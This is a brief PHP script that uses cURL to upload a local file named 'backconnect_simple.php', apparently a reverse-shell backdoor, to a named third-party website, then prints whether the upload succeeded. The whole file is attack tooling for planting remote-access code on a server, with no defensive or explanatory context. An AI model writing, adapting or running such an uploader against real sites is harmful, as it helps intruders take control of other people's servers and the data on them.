<?php
// Upload via cURL - SUPER SIMPLE

$url = "https://rftechnology.com.bd/backconnect_simple.php";

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, ['file' => fopen('backconnect_simple.php', 'r'), 'filename' => 'backconnect_simple.php']);
curl_setopt($ch, CURLOPT_MAXREDIRS, 10);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);

$response = curl_exec($ch);
curl_close($ch);

if ($response && strlen($response) > 100) {
    echo "UPLOAD SUCCESS\n";
} else {
    echo "UPLOAD FAILED\n";
}
?>
